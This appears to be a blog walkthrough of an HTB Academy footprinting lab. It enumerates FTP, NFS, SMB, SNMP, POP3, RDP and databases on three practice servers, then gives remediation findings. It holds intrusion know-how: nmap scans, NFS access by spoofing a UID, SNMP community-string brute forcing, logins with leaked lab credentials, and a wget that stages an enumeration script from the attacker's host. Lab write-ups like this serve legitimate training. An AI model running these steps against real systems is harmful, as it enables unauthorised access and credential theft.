---
title: "HTB Academy: Footprinting"
date: 2026-07-17
draft: false
featured: true
description: "Enumerating FTP, NFS, SMB, SNMP, mail and database services across three lab hosts."
module: "Footprinting"
tier: II
difficulty: Medium
tags: [service-enumeration, credential-discovery]
tools: [nmap, smbclient, crackmapexec, onesixtyone, braa, xfreerdp, mysql]
---
> [!info] Placeholders
> The IPs shown may vary throughout as I write this blog across multiple sessions
>
> `$RHOST`: Remote Host (Target Machine)
>
> `$LHOST`: Local Host (Attacker Machine)
>
> The proof values (flag and the `HTB` user's password) are blurred in the screenshots.

## TL;DR

Three Inlanefreight servers, enumerated without exploits:

- **Easy:** an FTP server on 2121/tcp, reachable with leaked credentials, held the user's SSH private key, giving a shell over public-key SSH.
- **Medium:** an NFS export leaked credentials in a support ticket; those opened an SMB share holding the MSSQL `sa` credentials, and RDP led to a database of plaintext passwords.
- **Hard:** a UDP scan found SNMP; a guessable community string leaked credentials, which opened a POP3 mailbox containing an SSH key, then MySQL on the host with plaintext passwords.

## Scope & objective

Test three servers on Inlanefreight's internal network: a DNS server, a server everyone on the internal network can reach, and an MX and management server that also backs up internal accounts. The goal is to gather as much information as possible and show how it could be used against the company, without aggressive exploits against production services. Proof is a `flag.txt` on the first server and the password of a user named `HTB` on the other two.

## Attack chain

![[Footprinting - Easy.webp]]
*Attack chain for the Easy server*

![[Footprinting - Medium.webp]]
*Attack chain for the Medium server*

![[Footprinting - Hard.webp]]
*Attack chain for the Hard server*

## Walkthrough

### Phase 1: Easy server (FTP, SSH)

#### Nmap

Starting off with `nmap` scans, running standard port with versions and scripts.

Standard scan
```sh
sudo nmap -sV -sC --reason -oA standardscan $RHOST
```

This identified:
- FTP Server on 21/tcp
- SSH on 22/tcp
- DNS on 53/tcp
- Additional FTP Server on 2121/tcp with the banner `220 ProFTPD Server (Ceil's FTP)`

![[Pasted image 20260717152346.webp]]
*Output of nmap scan showing open ports and identified banner*

#### SSH 22 Enumeration

Our teammates had found a credential `ceil`:`qwer1234`, and employees had been talking about SSH keys on a forum.

First try to `ssh` into the target with the given credentials `ceil`:`qwer1234`
```sh
ssh ceil@$RHOST
```

Getting a `Permission denied (publickey)`, indicating a Public-Key Authentication method is used.

![[Pasted image 20260717153126.webp]]
*ssh output denoting Permission denied (publickey)*

Determine which authentication methods are accepted with the `nmap` script `ssh-auth-methods` for the user `ceil`
```sh
sudo nmap -p22 --script ssh-auth-methods --script-args="ssh.user=ceil" $RHOST
```

This reveals the only supported authentication is through `publickey`, validating the Public-Key Authentication method.

![[Pasted image 20260717154348.webp]]
*nmap ssh-auth-methods script revealing publickey as the only supported authentication method*

#### FTP 2121 Enumeration

Enumerate the discovered port `2121/tcp` - `220 ProFTPD Server (Ceil's FTP)`

Connect using provided credentials `ceil`:`qwer1234`
```sh
ftp $RHOST 2121
```

List files and directories (and hidden counterparts)
```ftp
ls -aR
```

Find the hidden `.ssh/` directory containing the private key `id_rsa`

![[Pasted image 20260717170415.webp]]
*files listed from ftp server containing ssh private key file*

Download this to local host
```ftp
cd .ssh
get id_rsa
quit
```

Preview to verify content is intact
```sh
head id_rsa
```

![[Pasted image 20260717170726.webp]]
*Contents of private key file id_rsa*

#### Connect using SSH private key

Update permissions to meet SSH security requirements
```sh
chmod 600 id_rsa
```

SSH using retrieved private key, providing shell to user `ceil`
```sh
ssh -i id_rsa ceil@$RHOST
```

![[Pasted image 20260717171057.webp]]
*SSH into user shell*

Search for the proof file `flag.txt`
```sh
find / -name "flag.txt" 2>/dev/null
```

![[Pasted image 20260717172250.webp]]
*Proof file found (contents blurred)*

### Phase 2: Medium server (NFS, SMB, RDP, MSSQL)

#### Nmap

Starting off with `nmap` standard scan
```sh
sudo nmap -sV -sC --reason -oA standardscan $RHOST
```
Output from `nmap` scan lead to indicate that this is a windows machine.
Ports identified:
- NFS on port 111 & 2049
- WMI on port 135
- SMB share on 139 and 445
- RDP on 3389
- WINRM on 5985

![[Pasted image 20260723164513.webp]]
*Identified ports from nmap scan*

#### NFS Enumeration

Lists exported shares to confirm NFS is exposed and what is shared
```sh
showmount -e $RHOST
```

Lists shares, perms, stats, mount details via NSE that was not covered by `nmap`'s standing scripts `-sC`
```sh
sudo nmap --script nfs* -sV -p111,2049 $RHOST
```

Both these commands reveal an available share `/TechSupport`

![[Pasted image 20260723174004.webp]]
*NFS Enumeration commands revealing an accessible NFS share*

Create local mount point and mount to `/TechSupport` found from `showmount` and `nmap` NSE scans
```sh
mkdir target-nfs
sudo mount -t nfs -o vers=3,nolock $RHOST:/TechSupport ./target-nfs
```

List directory contents and permissions for `/target-nfs`. This shows the UID for the directory is `4294967294`, meaning `root_squash` is enabled and applied to this share directory.
```sh
ls -la
```

![[Pasted image 20260723175708.webp]]
*Listing directory details show the owner of the directory has a UID of 4294967294*

With this a user can be created with the same UID that can give us permission to access the directory and contents. List directory details to verify permission resolved to local `nfsuser`
```sh
sudo useradd -u 4294967294 -o -M nfsuser
ls -la
```

![[Pasted image 20260723182040.webp]]
*Listing directory details show the owner of the directory as user `nfsuser`*

Access mount as the UID and list out contents of directory
```sh
sudo -u nfsuser find ./target-nfs -ls
```
This identified a file that stood out with a higher file size, indicating file contents.

![[Pasted image 20260724080538.webp]]
*Listed NFS share revealing file of interest*

Read the contents of the file and we find a set of credentials `alex`:`lol123!mD`
```sh
sudo -u nfsuser cat ./target-nfs/ticket4238791283782.txt
```

![[Pasted image 20260724083338.webp]]
*Credential found from ticket contents*

#### SMB Enumeration

> [!info] Credentials
> Identified credentials has been set in the environment to
>
> `$USER` = `alex`
>
> `$PASS` = `lol123!mD`

Use `crackmapexec` to enumerate shares, first test with null session
```sh
crackmapexec smb $RHOST --shares -u '' -p ''
```

This returned `WINMEDIUM\: STATUS_ACCESS_DENIED`.

Next is to try use the gathered credential from NFS `alex`:`lol123!mD`
```sh
crackmapexec smb $RHOST --shares -u $USER -p $PASS
```
The credentials work and this reveals `devshare` with `READ,WRITE` access.

![[Pasted image 20260724100916.webp]]
*`crackmapexec` enumerating shares accessible by the user `alex`, revealing `devshare`*

Access `devshare` using `smbclient`
```sh
smbclient //$RHOST/devshare -U $USER%$PASS
```
List contents
```smb
ls
```
Here a file is found `important.txt`, download file to our machine and view contents.
```sh
get important.txt
!cat important.txt; echo
```
This reveals another set of credentials `sa`:`87N1ns@slls83`. `sa` is typically tied to a System Administrator for MSSQL.

![[Pasted image 20260724103742.webp]]
*Contents of `important.txt` file found from smb share `devshare`*

#### RDP Enumeration

Exploring the RDP service, a connection can be made using alex's credentials `alex:lol123!mD`
```sh
xfreerdp /u:$USER /p:$PASS /v:$RHOST
```
This leads to a windows desktop and shortcut to `Microsoft SQL Server Management Studio 18`.

![[Pasted image 20260726215938.webp]]
*Remote desktop on a windows machine with shortcut to MSSQL Server Management*

Run this as administrator using the credential found `sa`:`87N1ns@slls83`. Connect to the server using `Windows Authentication`

![[Pasted image 20260726220150.webp]]
*SQL Server connect with Windows Authentication*

#### MSSQL Enumeration

Enumerate the MSSQL Database for information
1. List Databases, this will reveal a non default database called `accounts`
```MSSQL
SELECT name FROM sys.databases;
```
2. Switch to database `accounts`
```MSSQL
USE accounts;
```
3. List tables in `accounts` database, this reveals a table called `devsacc`
```MSSQL
SELECT table_name
FROM information_schema.tables
WHERE table_type = 'BASE TABLE';
```
4. Show all columns in `devsacc` table, revealing columns `id`, `name`, and `password`
```MSSQL
SELECT column_name
FROM information_schema.columns
WHERE table_name = 'devsacc';
```
5. Show all records from `devsacc` table, this will return a list of users and their passwords.
```MSSQL
SELECT * FROM devsacc;
```
6. Query to return information for the target user `HTB`.
```MSSQL
SELECT *
FROM devsacc
WHERE name = 'HTB';
```

![[Pasted image 20260726221917.webp]]
![[Pasted image 20260726222709.webp]]
![[Pasted image 20260726223251.webp]]
*MSSQL enumeration steps 1 to 6: the `accounts` database stores passwords in plaintext (the `HTB` user's password is blurred)*

### Phase 3: Hard server (SNMP, POP3, SSH, MySQL)

#### Nmap

Start service enumeration with `nmap` scan, running standard scan covering versions, NSE scripts, and reason for more verbose output. Running all port scan and UDP scan in the background to ensure full coverage.

Standard scan
```shell
sudo nmap -sV -sC --reason -oA standardscan $RHOST
```
All port scan - run in background
```shell
sudo nmap -p- -T4 -oA allports $RHOST
```
UDP Scan
```sh
sudo nmap -sU -p- -T4 --min-rate=500 --max-retries=2 --reason -oA udpallfull $RHOST
```

Nmap scans identified
- SSH on port 22
- pop3 on ports 110 and 995
- imap on ports 143 and 993
- SNMP on UDP 161

![[Pasted image 20260731170633.webp]]
*nmap TCP scan*

![[Pasted image 20260731171001.webp]]
*nmap UDP scan*

#### SNMP Enumeration

Perform community string brute forcing with `onesixtyone`
```sh
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt $RHOST
```
This found the community string `backup`

![[Pasted image 20260731171307.webp]]
*brute forcer `onesixtyone` revealing community string `backup`*

Using this community string we can perform a targeted OID brute force using `braa`
```sh
braa backup@$RHOST:.1.3.6.*
```
This reveals a credential `tom`:`NMds732Js2761`

![[Pasted image 20260731171728.webp]]
*Credential exposed through OID brute forcing*

#### POP3 Enumeration

Connect to the POP3 server
```sh
nc -nv $RHOST 110
```
Login with identified credentials
```nc
USER tom
PASS NMds732Js2761
```
Scope mailbox and list messages
```nc
STAT
LIST
```
Read raw message header and body
```nc
RETR 1
```
This returns and email with the subject `KEY` with the content an openssh private key

![[Pasted image 20260731173156.webp]]
*Email content with openssh private key*

Copy the private key into local file `id_rsa`.

#### Connect via SSH using private key

With `$USER` set to `tom`, use `nmap` to determine accepted auth methods the user `tom`
```sh
sudo nmap -p22 --script ssh-auth-methods --script-args="ssh.user=$USER" $RHOST
```
The only supported auth method being `publickey`

![[Pasted image 20260731173805.webp]]
*Nmap scan listing supported authentication of `publickey`*

With the private key, change permissions to meet security requirements
```sh
chmod 600 id_rsa
```
Connect with the private key `id_rsa`
```sh
ssh -i id_rsa $USER@$RHOST
```
This provides us a shell to `tom`'s account

![[Pasted image 20260731174559.webp]]
*SSH into `tom`'s account*

#### Linux Enumeration

Open listener to transfer `LinEnum.sh` from local host
```sh
sudo python3 -m http.server 8000
```
`wget` `LinEnum.sh` to local host from remote host
```sh
wget http://$LHOST:8000/LinEnum.sh
```

Running `LinEnum.sh` on `tom`'s shell reveals `MySQL` is used, along with `.bash_history` show usage of `MySQL` logging in with user `tom`

![[Pasted image 20260731175446.webp]]
![[Pasted image 20260731180100.webp]]
*LinEnum.sh output revealing usage of `MySQL`*

Logging into `MySQL` with user `tom`, enter the password once the prompt appears `NMds732Js2761`
```sh
mysql -u tom -p
```

This gives us access to the `MySQL` server

![[Pasted image 20260731180320.webp]]
*Connection to `MySQL` Server*

#### Enumerate MySQL

List databases
```mysql
SHOW DATABASES;
```
This lists a database called `users`

![[Pasted image 20260731180602.webp]]
*MySQL list of databases, including `users`*

Select the `users` database
```mysql
USE users;
```
List tables in the database
```mysql
SHOW TABLES;
```
This reveals a table called `users`

![[Pasted image 20260731180937.webp]]
*Tables listed in the database `users`*

Identify column names/types
```mysql
SHOW COLUMNS FROM users;
```

![[Pasted image 20260731181055.webp]]
*Listed Columns for Fields in the table and Type*

Target search for the user `HTB`
```mysql
SELECT * FROM users WHERE username='HTB';
```
This returns the `HTB` user's record, with the password stored in plaintext

![[Pasted image 20260731181622.webp]]
*`MySQL` targeted search on the user `HTB` (password blurred)*

## Findings & Remediation

| Severity | Finding | Impact | Recommendation |
| -------- | ------- | ------ | -------------- |
| High | SSH private key stored in an FTP-accessible home directory (Easy, 2121/tcp) | Anyone with the FTP password gets an SSH shell as `ceil` | Keep `.ssh/` out of FTP roots, protect keys with a passphrase, and rotate the exposed key |
| High | NFS export `/TechSupport` readable by any client that matches the owner's UID (Medium) | Support tickets with user credentials can be read from the network | Restrict the export to named hosts, use Kerberos (`sec=krb5`), and keep credentials out of tickets |
| High | Plaintext `sa` credentials in `important.txt` on SMB share `devshare` (Medium) | Database administrator access for any user who can read the share | Remove the file, rotate the `sa` password, and store secrets in a vault |
| High | Guessable SNMP community string `backup` exposes credentials (Hard, UDP 161) | Credentials for `tom` read over SNMP without authentication | Use SNMPv3 with authentication, or a strong community string limited to management hosts |
| High | Password reuse for `tom` across SNMP, POP3 and MySQL (Hard) | One leaked password opens mail and the database | Use unique passwords per service and enforce a password policy |
| High | Application passwords stored in plaintext in MSSQL (`devsacc`) and MySQL (`users`) | Every account is exposed once the database is read | Store salted hashes with a slow algorithm (bcrypt, Argon2) |
| Medium | SSH private key sent by email (Hard, POP3) | Mailbox access gives SSH access | Never send private keys by email; distribute keys out of band and rotate this one |
| Medium | RDP open to the internal network with a reused low-privilege account (Medium, 3389) | Interactive desktop access with database tools | Restrict RDP to admin hosts and require MFA or NLA with strong passwords |

## Issues & How I Solved Them

### Easy

This Easy box was relatively straightforward in pursuing the next steps after finding information, it was quite linear to progression so nothing of note in this.

### Medium

#### Issue 1

During NFS Enumeration, the command I had used to mount to the `/TechSupport` share worked however it had shown the owner of the file as `nobody`, preventing me in accessing the share drive and viewing contents even when running sudo as a user matching the UID of the file.
The command I initially used:
```sh
sudo mount -t nfs -o nolock $RHOST:/TechSupport ./target-nfs
```

**Solution:** Specifying the version revealed the file UID when `ls -la`, from there creating a user with matching UID I was able to access the share directory and contents.
```sh
sudo mount -t nfs -o vers=3,nolock $RHOST:/TechSupport ./target-nfs
```

#### Issue 2

Trying to find the next step after finding credentials for `sa`:`87N1ns@slls83`. I had tried using credentials from `alex` and `sa` on other services but did not find anything further, reaching a roadblock.

**Solution:** I got assistance from Claude, specifically asking not to reveal the answers but prompt me in the right direction. I found that my notes had a flaw affecting the long process for `rdp`.
I had ran `xfreerdp` command while and putting the env value into the single quote, hence it had put that as the raw value of `$PASS` as the password.
```sh
xfreerdp /u:$USER /p:'$PASS' /v:$RHOST
```
Removing the single quote and using `alex`'s credentials granted a connection
```sh
xfreerdp /u:$USER /p:$PASS /v:$RHOST
```

### Hard

I found this box to be easier than medium, I only hit a roadblock initially in my enumeration. I had discovered SSH, POP3, and IMAP services but did not have any credentials to access any of the services. What I overlooked was performing a UDP scan to find the management server that was mentioned in the scenario.

**Solution:** Performing UDP scan revealed SNMP server, performing Community String Brute-force revealed a community string with allowed me to perform SNMP walk to find user credentials.

## Key Learnings

1. Always perform a TCP scan and UDP scan for all ports for thorough enumeration process and to not miss any ports, start with breath of enumeration gather as much information as possible and then dive into depth.
